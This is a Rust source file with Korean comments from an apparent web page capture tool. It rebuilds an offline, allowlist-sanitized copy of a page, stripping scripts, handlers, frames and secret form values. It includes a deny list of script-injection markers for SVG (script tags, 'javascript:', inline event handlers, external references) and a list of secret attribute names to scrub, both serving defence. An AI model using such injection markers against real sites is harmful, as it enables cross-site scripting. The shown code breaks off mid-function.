//! 살아 있는 DOM 직렬화(HTML 글)와 캡처한 하위 자원(MHTML 부분)에서 **오프라인 정제본**을 다시 짓는다.
//!
//! 허용 목록 재구성이다: 브라우저와 같은 규칙으로 트리를 읽고(`dom`, html5ever 트리 빌더), 트리를 걸으며 허용한 요소·속성만 새로 직렬화한다.
//! 스크립트·이벤트 처리기·프레임·객체·능동 SVG·메타 새로고침·base·미리 불러오기·양식 전송 속성·자동 재생·상태가 든 JSON은 만들지 않는다.
//! 모든 주소는 복사본 안의 자원 id(`r3`, `f1`, `c0`)로 바꾸고, 풀리지 않는 주소는 버린다. 스타일은 `<style>`이 아니라 따로 둔 CSS 자원(`c0`)을 `<link>`로 건다
//! (복사본의 CSP가 인라인 `<style>`을 막을 수 있게, 그리고 `<style>` 안의 `</style>`로 빠져나오는 길을 없애려고).
//! 비밀 칸(비밀번호·숨김·파일·카드·일회용 코드·이름이 비밀을 가리키는 칸)의 값과 `<textarea>`의 글은 남기지 않는다(`controls::sensitive_field`).
use super::css::{self, UrlMap};
use super::dom::{self, Dom, El, Id, Kind, Mode, Ns};
use super::mhtml::Part;
use super::patch::{self, PatchBox, Patcher};
use crate::controls;
use std::collections::{BTreeMap, HashMap, HashSet};
use url::Url;

/// 정제 한도.
#[derive(Debug, Clone)]
pub struct Limits {
    pub max_nodes: usize,
    /// 그림·글꼴·스타일시트 바이트의 합.
    pub max_resource_bytes: usize,
    /// 읽어 줄 문서 글의 크기.
    pub max_html_bytes: usize,
    /// 트리 깊이.
    pub max_depth: usize,
}

impl Default for Limits {
    fn default() -> Self {
        Limits { max_nodes: super::MAX_NODES, max_resource_bytes: super::MAX_RESOURCE_BYTES, max_html_bytes: super::MAX_HTML_BYTES, max_depth: 400 }
    }
}

pub struct Source<'a> {
    /// 문서 글(`getHTML` 직렬화).
    pub html: &'a str,
    /// 문서의 기준 주소(상대 주소를 풀 때).
    pub base: Url,
    /// 캡처한 하위 자원(MHTML 부분 + 캐시에서 얻은 글꼴·포스터).
    pub parts: &'a [Part],
    /// `data-tr-css=n`인 `<style>`이 글 대신 쓸 살아 있는 규칙 글(`js::HYBRID_CAPTURE`의 `css`).
    pub live_css: &'a [String],
    /// `data-tr-an=n`인 요소의 애니메이션 표지(`js::HYBRID_CAPTURE`의 `anim`): 맨 앞의 시작 시각은 자리 잡는 동안만 걸리는 규칙으로(`FREEZE_CSS`),
    /// 스크립트 애니메이션의 지금 값은 요소의 `style`에 덧붙인다.
    pub anim: &'a [String],
    /// 이번 재료 모으기가 `attr()` 표지(`data-tr-ar="<nonce> 이름…"`) 맨 앞에 적은 무작위 값(`js::HYBRID_CAPTURE`의 `arNonce`). 이 값으로 시작하지 않는 표지는
    /// 페이지가 스스로 단 것이라 믿지 않는다. 비었으면 어느 표지도 믿지 않는다.
    pub ar_nonce: &'a str,
    /// 재료 모으기가 그려진 요소의 끝난 애니메이션을 다 찾지 못했다(`js::HYBRID_CAPTURE`의 `animCut`): 자리 잡는 동안 모든 요소에 끝난 것으로 두는 시작 시각을 건다(`FREEZE_CUT_CSS`).
    pub anim_cut: bool,
    /// 동결 때 정의돼 있던 사용자 정의 요소 이름(`js::HYBRID_CAPTURE`의 `defined`). 복사본에는 스크립트가 없어 어느 것도 정의되지 않으므로
    /// 스타일의 `:defined`가 이 이름들도 고르게 바꾼다(`defined_rewrite`).
    pub defined: &'a [String],
    /// 그려진 글이 쓰던 불러온 웹 글꼴 이름(소문자, `js::HYBRID_CAPTURE`의 `fonts`). 복사본의 `@font-face`에 쓸 수 있는 출처가 없는 이름은 `Stats::fonts_missing`에 오른다.
    pub fonts: &'a [String],
    /// 기준 화면 밖에서 살아 있는 상자를 찍어 본 빈 상자(프레임, 담지 못한 `blob:` 그림)의 바탕: (요소의 표지 `data-tr-bk`, 칠할 색). 색이 None이면
    /// 그 상자가 페이지 바탕과 같은 색으로 보였다(칠하지 않는다). 여기 없는 상자는 요소 자신의 바탕 그대로다(`hybrid::capture`의 `painted`).
    pub fills: &'a [(String, Option<[u8; 3]>)],
}

impl<'a> Source<'a> {
    /// 살아 있는 규칙·애니메이션 값이 없는 재료.
    pub fn new(html: &'a str, base: Url, parts: &'a [Part]) -> Source<'a> {
        Source { html, base, parts, live_css: &[], anim: &[], ar_nonce: "", anim_cut: false, defined: &[], fonts: &[], fills: &[] }
    }
}

/// `attr()` 표지(`data-tr-ar`)가 이번 재료 모으기가 단 것이고 이름 `kl`을 담는가: 맨 앞 낱말이 `nonce`(비지 않음)와 같아야 한다.
fn ar_mark_names(mark: &str, nonce: &str, kl: &str) -> bool {
    let mut words = mark.split_ascii_whitespace();
    !nonce.is_empty() && words.next() == Some(nonce) && words.any(|n| n.eq_ignore_ascii_case(kl))
}

/// 복사본의 멈춤 스타일(문서 `<head>`와 그림자 루트마다 맨 앞에 건다). 복사본은 애니메이션·전환을 끄지 않는다: 마우스를 올리면 바뀌는 것과 그 전환·애니메이션이
/// 살아 있는 페이지처럼 돈다. 다만 복사본이 자리 잡는 동안(정제본의 `<html data-tr-settle>`, 검증 대상에서는 끝까지)은 동결 때의 화면 그대로 열리게 한다:
/// - 전환을 끈다. 불러오는 동안 스타일이 바뀐 요소(본문의 스타일시트가 늦게 걸렸다)와 `@starting-style`이 처음부터 끝 값으로 그려진다(검증 대상이 찍는 화면과 같다).
/// - 동결 때 돌던 CSS 애니메이션은 요소마다 그 순간부터 이어 돌게 시작 시각을 옮기고(`data-tr-an`·`data-tr-pa`의 규칙), 그려진 요소의 끝난 애니메이션은 다시 돌지 않게
///   아주 오래전에 시작한 것으로 둔다. 가상 요소(::before·::after)는 요소마다 찾아보지 않으므로 여기서 모두 오래전에 시작한 것으로 둔다(동결 때 돌던 것은 그 요소만 고르는
///   더 구체적인 규칙이 이긴다).
/// 자리를 잡으면 복사본의 입력 기록(`cover::copy_rec_script`의 `settle`)이 그때 있는 CSS 애니메이션의 시작 시각을 그 애니메이션 객체에 옮겨 쥐고(그 사이 잠깐
/// `data-tr-grab`으로 값을 쥐지 않고 끝난 것까지 목록에 오르게 한다) 표지를 거둔다. 그 뒤로는 이 규칙들이 걸리지 않아 상태에 따라 새로 붙는 애니메이션(마우스를 올리면
/// 도는 것, 마우스를 올려야 보이는 메뉴·말풍선의 등장)은 살아 있는 페이지처럼 처음부터 돈다.
/// 그림자 루트 안은 `:root`가 없어 `:host-context(html[…])`로 같은 표지를 본다(크로미움).
/// 맨 앞의 계층(`@layer`)에 둔 `!important`라 페이지의 `!important` 규칙보다 앞선다(중요 선언은 먼저 선언된 계층이 이긴다). 요소의 `style` 속성의 `!important`만 이것을 이긴다.
pub const FREEZE_CSS: &str = "@layer tr-freeze{\
:root[data-tr-settle] *,:root[data-tr-settle] ::before,:root[data-tr-settle] ::after{transition:none!important}\
:host-context(html[data-tr-settle]) *,:host-context(html[data-tr-settle]) ::before,:host-context(html[data-tr-settle]) ::after{transition:none!important}\
:root[data-tr-settle] ::before,:root[data-tr-settle] ::after{animation-delay:-1000000s!important}\
:host-context(html[data-tr-settle]) ::before,:host-context(html[data-tr-settle]) ::after{animation-delay:-1000000s!important}\
:root[data-tr-grab] *,:root[data-tr-grab] ::before,:root[data-tr-grab] ::after{animation-fill-mode:forwards!important}\
:host-context(html[data-tr-grab]) *,:host-context(html[data-tr-grab]) ::before,:host-context(html[data-tr-grab]) ::after{animation-fill-mode:forwards!important}}";
/// 재료 모으기가 그려진 요소의 끝난 애니메이션을 다 찾지 못했을 때(`Source::anim_cut`) `FREEZE_CSS`에 더하는 규칙: 자리 잡는 동안 요소도 모두 오래전에 시작한 것으로 둔다
/// (값을 쥐지 않고 끝난 애니메이션이 다시 돌지 않는다). 자리를 잡은 뒤에는 걸리지 않아 마우스를 올리면 새로 붙는 애니메이션은 처음부터 돈다.
/// `<html>` 자신도 같다(`:root[data-tr-settle] *`는 그 아래만 고른다).
pub const FREEZE_CUT_CSS: &str = "@layer tr-freeze{:root[data-tr-settle] *{animation-delay:-1000000s!important}:root[data-tr-settle]{animation-delay:-1000000s!important}:host-context(html[data-tr-settle]) *{animation-delay:-1000000s!important}}";

/// 자리 잡는 동안에만 걸리는 규칙(문서와 그림자 루트 안 두 벌). `tail`: 고를 선택자(`[data-tr-an="3"]`·`[data-tr-pa="0"]::before`).
/// 문서 쪽은 `<html>` 자신도 고른다(`:root[data-tr-settle][data-tr-an="3"]`): 뿌리 요소의 애니메이션도 동결 때 순간에서 이어 돈다. 그림자 루트 안에는 `<html>`이 없다
fn settle_rule(tail: &str, decls: &str) -> String {
    format!(":root[data-tr-settle] {tail},:root[data-tr-settle]{tail}{{{decls}}}:host-context(html[data-tr-settle]) {tail}{{{decls}}}")
}

/// 애니메이션 표지 글(`속성:값 !important;` 이어붙임, `js::HYBRID_CAPTURE`의 `anim`)을 맨 앞의 시작 시각 선언(`animation-delay`·`animation-play-state`)과
/// 나머지(스크립트 애니메이션의 지금 값)로 나눈다. 시작 시각 선언은 시간·낱말·쉼표만 담은 것만 받는다(아니면 거기서 멈추고 나머지로 둔다).
fn split_timing(decls: &str) -> (String, &str) {
    let mut timing = String::new();
    let mut rest = decls.trim_start();
    while let Some(prop) = ["animation-delay:", "animation-play-state:"].into_iter().find(|p| rest.starts_with(p)) {
        let Some(end) = rest.find(';') else { break };
        let value = &rest[prop.len()..end];
        if value.trim().is_empty() || !value.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b',' | b'-' | b' ' | b'!')) {
            break;
        }
        timing.push_str(&rest[..=end]);
        rest = rest[end + 1..].trim_start();
    }
    (timing, rest)
}

#[derive(Debug, Clone)]
pub struct Resource {
    pub id: String,
    pub mime: &'static str,
    pub bytes: Vec<u8>,
}

#[derive(Debug, Default, Clone)]
pub struct Stats {
    pub nodes: usize,
    pub dropped_elements: BTreeMap<String, usize>,
    pub dropped_attrs: BTreeMap<String, usize>,
    /// 캡처에 없었거나 허용되지 않아 풀리지 않은 자원 주소의 수.
    pub missing: usize,
    /// 풀리지 않은 주소(시험이 본다. 저장하거나 로그에 남기지 않는다).
    pub missing_urls: Vec<String>,
    pub resources: usize,
    pub resource_bytes: usize,
    pub css_files: usize,
    pub shadow_roots: usize,
    pub scrubbed_values: usize,
    pub boxes: usize,
    pub canvases: usize,
    /// 기준 화면에서 오린 조각으로 바꾼 요소 수(`patch`), 그중 일부만 담긴 것.
    pub patched: usize,
    pub patched_partly: usize,
    /// 살아 있던 페이지의 그려진 글이 쓰던 웹 글꼴 가운데 복사본의 `@font-face`에 쓸 수 있는 출처(복사본 안의 파일·`local()`)가 없는 것(`Source::fonts`).
    /// 비지 않으면 복사본은 그 글을 다른 글꼴로 그린다(아이콘 글꼴이면 아이콘 대신 이름 글자가 보인다).
    pub fonts_missing: Vec<String>,
}

#[derive(Debug, Clone)]
pub struct Sanitized {
    pub document: String,
    pub resources: Vec<Resource>,
    pub stats: Stats,
    /// 안쪽 스크롤 상자들의 위치(문서 순서, `data-tr-sc`).
    pub scrolls: Vec<(i64, i64)>,
}

impl Sanitized {
    /// 문서와 자원을 복제하지 않고 소유권째 꺼낸다: (문서 바이트, [(자원 id, 종류, 바이트)], 안쪽 스크롤 상자들).
    pub fn into_parts(self) -> (Vec<u8>, Vec<(String, String, Vec<u8>)>, Vec<(i64, i64)>) {
        let files = self.resources.into_iter().map(|r| (r.id, r.mime.to_string(), r.bytes)).collect();
        (self.document.into_bytes(), files, self.scrolls)
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Failure {
    TooLarge,
    TooManyNodes,
    TooDeep,
    ResourceBudget,
}

impl Failure {
    pub fn reason(&self) -> &'static str {
        match self {
            Failure::TooLarge => "document_too_large",
            Failure::TooManyNodes => "too_many_nodes",
            Failure::TooDeep => "too_deep",
            Failure::ResourceBudget => "resource_budget",
        }
    }
}

const VOID: &[&str] = &["area", "base", "br", "col", "embed", "hr", "img", "input", "link", "meta", "source", "track", "wbr", "param", "frame", "basefont", "bgsound", "keygen"];

const HTML_OK: &[&str] = &[
    "html", "body", "main", "header", "footer", "nav", "section", "article", "aside", "h1", "h2", "h3", "h4", "h5", "h6", "hgroup", "div", "span", "p", "a", "ul", "ol", "li", "dl", "dt", "dd", "table", "caption", "colgroup", "col",
    "thead", "tbody", "tfoot", "tr", "td", "th", "img", "figure", "figcaption", "blockquote", "pre", "code", "kbd", "samp", "var", "em", "strong", "small", "s", "i", "b", "u", "mark", "sub", "sup", "br", "hr", "wbr", "abbr", "cite",
    "q", "dfn", "time", "data", "del", "ins", "details", "summary", "dialog", "menu", "form", "fieldset", "legend", "label", "input", "button", "select", "optgroup", "option", "datalist", "textarea", "output", "progress", "meter",
    "address", "bdi", "bdo", "ruby", "rt", "rp", "center", "font", "big", "tt", "strike", "slot", "search", "picture", "map", "area",
];

/// 하위 트리째 버리는 요소(내용도 화면에 쓰이지 않는다).
const DROP_SUBTREE: &[&str] = &[
    "script", "noscript", "object", "embed", "applet", "iframe", "frame", "frameset", "noframes", "noembed", "xmp", "plaintext", "param", "base", "basefont", "bgsound", "portal", "fencedframe", "track", "source",
];

/// 같은 크기의 빈 상자로 바꾸는 요소.
const BOX_ELEMENTS: &[&str] = &["iframe", "frame", "object", "embed", "applet", "canvas", "audio", "portal", "fencedframe"];

/// 기준 화면에서 오린 조각(`patch`)으로 바꿀 수 있는 요소(캡처 스크립트가 `data-tr-pt`를 단 것).
const PATCHABLE: &[&str] = &["iframe", "frame", "object", "embed", "applet", "canvas", "video", "portal", "fencedframe"];

const SVG_OK: &[&str] = &[
    "svg", "g", "path", "circle", "ellipse", "rect", "line", "polyline", "polygon", "text", "tspan", "textpath", "defs", "symbol", "use", "lineargradient", "radialgradient", "stop", "clippath", "mask", "pattern", "title", "desc", "image",
    "filter", "marker", "switch", "a", "style", "femerge", "femergenode", "feoffset", "fegaussianblur", "feflood", "fecomposite", "fecolormatrix", "feblend", "fedropshadow", "femorphology", "feturbulence", "fedisplacementmap",
    "fecomponenttransfer", "fefunca", "fefuncb", "fefuncg", "fefuncr", "feconvolvematrix", "fediffuselighting", "fespecularlighting", "fedistantlight", "fepointlight", "fespotlight", "fetile", "feimage",
];

/// 모든 요소에 허용하는 속성.
const GLOBAL_ATTR: &[&str] = &["id", "class", "lang", "dir", "title", "role", "hidden", "slot", "part", "inert", "popover", "translate"];

/// 화면에 아무 일도 하지 않지만 스타일이 선택자로 고르는 데 쓰는 의미 속성(RDFa·마이크로데이터: 위키백과의 그림 상자는 `figure[typeof~="mw:File/Thumb"].mw-halign-right`로 떠 있다).
/// `data-*`와 같은 규칙으로 다룬다: 선택자가 쓰는 속성만, 선택자에 적힌 글과 같은 값만 남는다.
const SELECTOR_ATTR: &[&str] = &["typeof", "property", "itemprop", "itemtype", "itemscope"];

/// 요소에 따라 허용하는 속성(HTML).
const ELEM_ATTR: &[&str] = &[
    "alt", "width", "height", "colspan", "rowspan", "headers", "scope", "open", "checked", "selected", "disabled", "readonly", "placeholder", "type", "name", "for", "media", "min", "max", "step", "value", "low", "high", "optimum",
    "rows", "cols", "wrap", "size", "multiple", "maxlength", "minlength", "label", "span", "start", "reversed", "controls", "datetime", "cite", "align", "valign", "bgcolor", "color", "face", "border", "cellpadding", "cellspacing",
    "nowrap", "shape", "coords", "dirname", "hspace", "vspace", "clear", "noshade", "compact", "text", "link", "vlink", "alink", "background", "marginwidth", "marginheight", "leftmargin", "topmargin",
];

/// 입력 상태나 글자 값을 실어 나를 수 있는 속성. 사용자 정의 요소(이름에 `-`)와 양식 칸이 아닌 요소에는 남기지 않는다(아래 `state_attr_ok`).
const STATE_ATTR: &[&str] = &["value", "checked", "selected", "text", "label"];

/// 선택자가 골라도 복사본에 남기지 않는 속성: 주소를 담는 것(복사본이 바깥으로 가거나 다른 것을 불러온다), 복사본을 움직이게 하는 것(편집·포커스·끌기·양식 전송·불러오기 방식),
/// 문서 머리의 것. 처리기(`on…`)와 `style`, 상태 속성(`STATE_ATTR`)은 따로 막는다.
const ACTIVE_ATTR: &[&str] = &[
    "href", "src", "srcset", "srcdoc", "action", "formaction", "poster", "background", "data", "codebase", "cite", "longdesc", "usemap", "manifest", "ping", "lowsrc", "dynsrc",
    "archive", "classid", "profile", "itemid", "xmlns", "content", "http-equiv", "charset", "integrity", "nonce", "sandbox", "allow", "target", "download", "rel", "rev",
    "referrerpolicy", "crossorigin", "loading", "decoding", "fetchpriority", "autofocus", "contenteditable", "tabindex", "accesskey", "draggable", "autoplay", "form", "formtarget",
    "formmethod", "formenctype", "formnovalidate", "method", "enctype", "accept-charset", "is", "popovertarget", "popovertargetaction", "commandfor", "command", "shadowrootmode",
];

/// 선택자(`[이름…]`)가 고르면 그 이름을 복사본에 남길 수 있는 속성인가. 사이트가 지어 쓴 속성(`x-menu[collapsed]`, `div[state=closed]`)이 빠지면 그 선택자가 맞지 않아
/// 살아 있는 페이지가 숨긴 메뉴가 복사본에 펼쳐졌다. 값은 `data-*`처럼 선택자에 적힌 글로만 남는다(`DataUse::value_for`).
/// 이름은 영문으로 시작하고 영숫자·`-`·`_`만이다. 처리기·`style`·상태 속성·주소와 능동 속성(`ACTIVE_ATTR`)은 아니다. 늘 남기는 속성(`GLOBAL_ATTR`·`ELEM_ATTR`·`aria-*`)은 제 길로 간다.
fn selector_attr(name: &str) -> bool {
    if (name.starts_with("data-") && name.len() > 5) || SELECTOR_ATTR.contains(&name) {
        return true;
    }
    name.as_bytes().first().is_some_and(u8::is_ascii_alphabetic)
        && name.bytes().all(|c| c.is_ascii_alphanumeric() || c == b'-' || c == b'_')
        && !name.starts_with("on")
        && !name.starts_with("aria-")
        && name != "style"
        && ![GLOBAL_ATTR, ELEM_ATTR, STATE_ATTR, ACTIVE_ATTR].iter().any(|l| l.contains(&name))
}

/// 이 요소의 이 상태 속성을 복사본에 남겨도 되는가. 기본은 **아니오**이고, 값을 읽는 규칙을 아는 기본 요소만 남긴다.
/// - `input`: 값은 `input()`이 공유 비밀 칸 규칙(`controls::sensitive_field`)으로 따로 지운다. 체크 상태는 남긴다.
/// - `option`: 선택 상태와 값. 비밀 값을 고르는 선택 상자(`ctx.secret_select`) 안에서는 둘 다 지운다.
/// - `button`: 값은 이름·id가 비밀 칸을 가리키지 않을 때만.
/// - `li`·`progress`·`meter`: 숫자일 때만(목록 번호·진행도). `data`: 짧은 평범한 글일 때만.
/// - `optgroup`의 `label`은 화면에 보이는 묶음 이름이다.
fn state_attr_ok(e: &El, ctx: Ctx, name: &str, attr: &str, value: &str) -> bool {
    let numeric = || !value.is_empty() && value.len() <= 12 && value.bytes().all(|c| c.is_ascii_digit() || matches!(c, b'.' | b'-'));
    match (name, attr) {
        ("input", "value") | ("input", "checked") => true,
        ("option", "selected") | ("option", "value") => !ctx.secret_select,
        ("option", "label") | ("optgroup", "label") => true,
        // 옛 `<body text=색>`의 글자 색
        ("body", "text") => true,
        ("button", "value") => !controls::sensitive_field("button", "", e.attr("name").unwrap_or(""), e.attr("id").unwrap_or(""), ""),
        ("li", "value") | ("progress", "value") | ("meter", "value") => numeric(),
        ("data", "value") => plain_data_value(value),
        _ => false,
    }
}

/// 고른 값을 접근성 속성으로 알리는 상태 속성. 비밀 값을 고르는 위젯 안에서는 `selected`·`value`와 같이 남기지 않는다(`aria-selected="true"`가 고른 옵션을 드러낸다).
const ARIA_STATE: &[&str] = &["aria-selected", "aria-checked", "aria-pressed", "aria-current", "aria-valuenow", "aria-valuetext", "aria-activedescendant"];

/// 비밀 칸의 이름으로 보이는 `data-` 속성인가(`data-api_key`, `data-session-id` …). 이름을 `-`·`_`로 쪼개 낱말 단위로 보고(`data-author`는 `auth`가 아니다),
/// 공유 비밀 이름 목록(`controls::sensitive_text`)도 함께 쓴다. 이런 이름의 속성은 실제 값을 절대 남기지 않는다.
fn secret_attr_name(name: &str) -> bool {
    controls::sensitive_text(name)
        || name.split(|c: char| !c.is_ascii_alphanumeric()).any(|t| {
            matches!(t, "key" | "keys" | "apikey" | "auth" | "authorization" | "session" | "sessionid" | "sid" | "jwt" | "bearer" | "cookie" | "csrf" | "xsrf" | "credential" | "credentials" | "private" | "nonce" | "signature")
        })
}

fn is_void(name: &str) -> bool {
    VOID.contains(&name)
}

fn esc_text(s: &str, out: &mut String) {
    for c in s.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '\u{a0}' => out.push_str("&nbsp;"),
            c => out.push(c),
        }
    }
}

fn esc_attr(s: &str) -> String {
    let mut o = String::with_capacity(s.len() + 4);
    for c in s.chars() {
        match c {
            '&' => o.push_str("&amp;"),
            '"' => o.push_str("&quot;"),
            '<' => o.push_str("&lt;"),
            '>' => o.push_str("&gt;"),
            '\u{a0}' => o.push_str("&nbsp;"),
            c => o.push(c),
        }
    }
    o
}

/// 앞뒤 공백을 뺀 글이 `prefix`로 시작하는가(대소문자 무시).
fn starts_ci(s: &str, prefix: &str) -> bool {
    s.len() >= prefix.len() && s.is_char_boundary(prefix.len()) && s[..prefix.len()].eq_ignore_ascii_case(prefix)
}

/// 자원 바이트의 앞부분으로 종류를 알아낸다. 허용하는 그림·글꼴만 돌려주고, 선언된 종류는 믿지 않는다.
pub fn sniff(b: &[u8]) -> Option<&'static str> {
    let starts = |p: &[u8]| b.len() >= p.len() && &b[..p.len()] == p;
    if starts(b"\x89PNG\r\n\x1a\n") {
        Some("image/png")
    } else if starts(&[0xFF, 0xD8, 0xFF]) {
        Some("image/jpeg")
    } else if starts(b"GIF87a") || starts(b"GIF89a") {
        Some("image/gif")
    } else if b.len() >= 12 && &b[..4] == b"RIFF" && &b[8..12] == b"WEBP" {
        Some("image/webp")
    } else if b.len() >= 12 && &b[4..8] == b"ftyp" && matches!(&b[8..12], b"avif" | b"avis") {
        Some("image/avif")
    } else if starts(b"BM") && b.len() > 14 {
        Some("image/bmp")
    } else if starts(&[0, 0, 1, 0]) && b.len() > 6 {
        Some("image/x-icon")
    } else if starts(b"wOF2") {
        Some("font/woff2")
    } else if starts(b"wOFF") {
        Some("font/woff")
    } else if starts(&[0, 1, 0, 0]) || starts(b"true") {
        Some("font/ttf")
    } else if starts(b"OTTO") {
        Some("font/otf")
    } else {
        let head = String::from_utf8_lossy(&b[..b.len().min(512)]).to_string();
        let t = head.trim_start_matches('\u{feff}').trim_start();
        (starts_ci(t, "<svg") || (starts_ci(t, "<?xml") && head.to_ascii_lowercase().contains("<svg"))).then_some("image/svg+xml")
    }
}

/// 그림이 여러 장면으로 움직이는가(GIF의 그림 둘 이상, APNG의 `acTL` 장면 둘 이상, 움직이는 WebP의 `VP8X` 표지, AVIF 이어 그림 `avis`).
/// 복사본의 그림은 불러온 때부터 첫 장면으로 다시 돌아 동결 때 보이던 장면과 다르다(`Walker::animated_img`). 모르는 형식·깨진 바이트는 움직이지 않는 것으로 본다.
pub fn animated(b: &[u8]) -> bool {
    match sniff(b) {
        Some("image/gif") => gif_frames(b) > 1,
        Some("image/png") => apng_frames(b) > 1,
        // RIFF 머리(12) 뒤 첫 덩어리가 `VP8X`면 그 내용의 첫 바이트가 표지다(0x02: 움직임)
        Some("image/webp") => b.len() > 20 && &b[12..16] == b"VP8X" && b[20] & 0x02 != 0,
        Some("image/avif") => {
            // `ftyp` 상자: 주 상표(8..12)와 호환 상표들(16..상자 끝)
            let size = (u32::from_be_bytes([b[0], b[1], b[2], b[3]]) as usize).min(b.len());
            &b[8..12] == b"avis" || b.get(16..size).is_some_and(|c| c.chunks_exact(4).any(|s| s == b"avis"))
        }
        _ => false,
    }
}

/// GIF의 그림 수(둘을 세면 멈춘다). 블록을 차례로 건너며 그림 서술자(`0x2C`)를 센다.
fn gif_frames(b: &[u8]) -> usize {
    let table = |flags: u8| if flags & 0x80 != 0 { 3usize << ((flags & 7) + 1) } else { 0 };
    // 길이가 앞에 붙은 하위 블록들을 0 블록까지 건넌다
    let skip = |mut i: usize| -> Option<usize> {
        loop {
            let n = *b.get(i)? as usize;
            i += 1 + n;
            if n == 0 {
                return Some(i);
            }
        }
    };
    let Some(&flags) = b.get(10) else { return 0 };
    let mut i = 13 + table(flags);
    let mut frames = 0;
    while frames < 2 {
        match b.get(i) {
            Some(0x2C) => {
                let Some(&f) = b.get(i + 9) else { break };
                // 서술자 10바이트, 지역 색 표, LZW 최소 부호 크기 1바이트, 그림 데이터. 데이터가 끝까지 있는 그림만 센다
                match skip(i + 10 + table(f) + 1) {
                    Some(n) => {
                        frames += 1;
                        i = n;
                    }
                    None => break,
                }
            }
            Some(0x21) => match skip(i + 2) {
                Some(n) => i = n,
                None => break,
            },
            _ => break,
        }
    }
    frames
}

/// APNG의 장면 수(`acTL`의 `num_frames`). 그림 데이터(`IDAT`)보다 앞에 없으면 보통 PNG다(0).
fn apng_frames(b: &[u8]) -> u32 {
    let mut i = 8;
    while let Some(head) = b.get(i..i + 8) {
        let len = u32::from_be_bytes([head[0], head[1], head[2], head[3]]) as usize;
        match &head[4..8] {
            b"acTL" => return b.get(i + 8..i + 12).map_or(0, |n| u32::from_be_bytes([n[0], n[1], n[2], n[3]])),
            b"IDAT" | b"IEND" => return 0,
            _ => i = i.saturating_add(12).saturating_add(len),
        }
    }
    0
}

/// 그림으로 불러도 안전한 SVG인가: 스크립트·바깥 참조가 될 만한 것이 없어야 한다(있으면 그림을 쓰지 않는다).
fn svg_safe(b: &[u8]) -> bool {
    if b.len() > 512 * 1024 {
        return false;
    }
    let low = String::from_utf8_lossy(b).to_ascii_lowercase();
    ["<script", "<foreignobject", "<iframe", "<!entity", "<!doctype", "javascript:", "<use", "<animate", "<set ", "<handler", "xlink:href=\"http", "href=\"http", "href='http", "@import", "<?xml-stylesheet"].iter().all(|bad| !low.contains(bad))
        && !contains_handler(&low)
}

/// 소문자 글에 `on<이름>=` 처리기 속성이 있는가.
fn contains_handler(low: &str) -> bool {
    let b = low.as_bytes();
    let mut i = 0;
    while i + 3 < b.len() {
        if b[i] == b'o' && b[i + 1] == b'n' && (i == 0 || b[i - 1].is_ascii_whitespace() || b[i - 1] == b'"' || b[i - 1] == b'\'' || b[i - 1] == b'/') {
            let mut j = i + 2;
            while j < b.len() && b[j].is_ascii_alphabetic() {
                j += 1;
            }
            if j > i + 2 {
                let mut k = j;
                while k < b.len() && b[k].is_ascii_whitespace() {
                    k += 1;
                }
                if k < b.len() && b[k] == b'=' {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

fn norm_url(u: &str) -> String {
    u.split('#').next().unwrap_or("").to_string()
}

struct Res<'a> {
    parts: HashMap<String, &'a Part>,
    /// 주소(또는 data: 글 전체) → 자원 id
    names: HashMap<String, String>,
    files: Vec<Resource>,
    total: usize,
    budget: usize,
    next: usize,
    blank: Option<String>,
    stats: Stats,
    over_budget: bool,
    css_total: usize,
    /// 먼저 만들어 두고 아직 담지 않은 프레임·비디오·캔버스 조각의 바이트(`Walker::prepare_patches`): 움직이는 그림의 장면 조각(`push_still`)은 이만큼을 남겨 두고 담는다.
    reserved: usize,
}

impl<'a> Res<'a> {
    fn push_media(&mut self, mime: &'static str, bytes: Vec<u8>) -> Option<String> {
        if self.total + bytes.len() > self.budget {
            self.over_budget = true;
            return None;
        }
        Some(self.push(mime, bytes))
    }

    /// 움직이는 그림 자리에 깔 장면 조각(`Walker::animated_img`)을 담는다. 자원 한도를 넘으면 None일 뿐 복사본 전체를 버리지 않는다(`over_budget`을 켜지 않는다):
    /// 조각은 덤이라 부른 쪽이 원본 그림의 길로 가고, 그 길의 한도 규칙만 걸린다. 먼저 만든 프레임·비디오·캔버스 조각의 몫(`reserved`)은 건드리지 않는다
    /// (문서 앞쪽의 작은 움직이는 그림들이 뒤의 지도 조각을 자원 한도 밖으로 밀어내지 않게).
    fn push_still(&mut self, bytes: Vec<u8>) -> Option<String> {
        if self.total + self.reserved + bytes.len() > self.budget {
            return None;
        }
        Some(self.push("image/webp", bytes))
    }

    /// 원본 그림의 고유 크기(`w`×`h` CSS px)를 가진 빈 SVG(`Walker::animated_img`의 자리 그림). 투명 1x1이 아니라 이것을 두어 `height:auto`·`max-width:100%` 같은
    /// 페이지의 규칙이 살아 있던 그림처럼 상자를 정한다(창을 좁히거나 확대해도 상자가 원래 비율로 따라 줄어든다). 크기마다 하나만 담고, 수십 바이트라 한도를 보지 않는다(`blank_id`처럼).
    fn holder_id(&mut self, w: u32, h: u32) -> String {
        let key = format!("tr-holder:{w}x{h}");
        if let Some(n) = self.names.get(&key) {
            return n.clone();
        }
        let id = self.push("image/svg+xml", format!("<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"{w}\" height=\"{h}\"></svg>").into_bytes());
        self.names.insert(key, id.clone());
        id
    }

    fn push(&mut self, mime: &'static str, bytes: Vec<u8>) -> String {
        self.total += bytes.len();
        let prefix = if mime.starts_with("font/") { 'f' } else { 'r' };
        let id = format!("{prefix}{}", self.next);
        self.next += 1;
        self.files.push(Resource { id: id.clone(), mime, bytes });
        self.stats.resources += 1;
        self.stats.resource_bytes += self.files.last().map(|f| f.bytes.len()).unwrap_or(0);
        id
    }

    fn missing(&mut self, what: &str) {
        self.stats.missing += 1;
        if self.stats.missing_urls.len() < 64 {
            self.stats.missing_urls.push(what.chars().take(120).collect());
        }
    }

    fn from_data_url(&mut self, whole: &str) -> Option<String> {
        if let Some(n) = self.names.get(whole) {
            return Some(n.clone());
        }
        let rest = whole.get(5..)?;
        let (meta, payload) = rest.split_once(',')?;
        // 크기를 풀기 전에 가늠해 한도를 넘는 것은 풀지 않는다
        if payload.len() > self.budget.saturating_sub(self.total).saturating_mul(2) + 64 {
            self.over_budget = true;
            return None;
        }
        let body = if meta.to_ascii_lowercase().contains(";base64") {
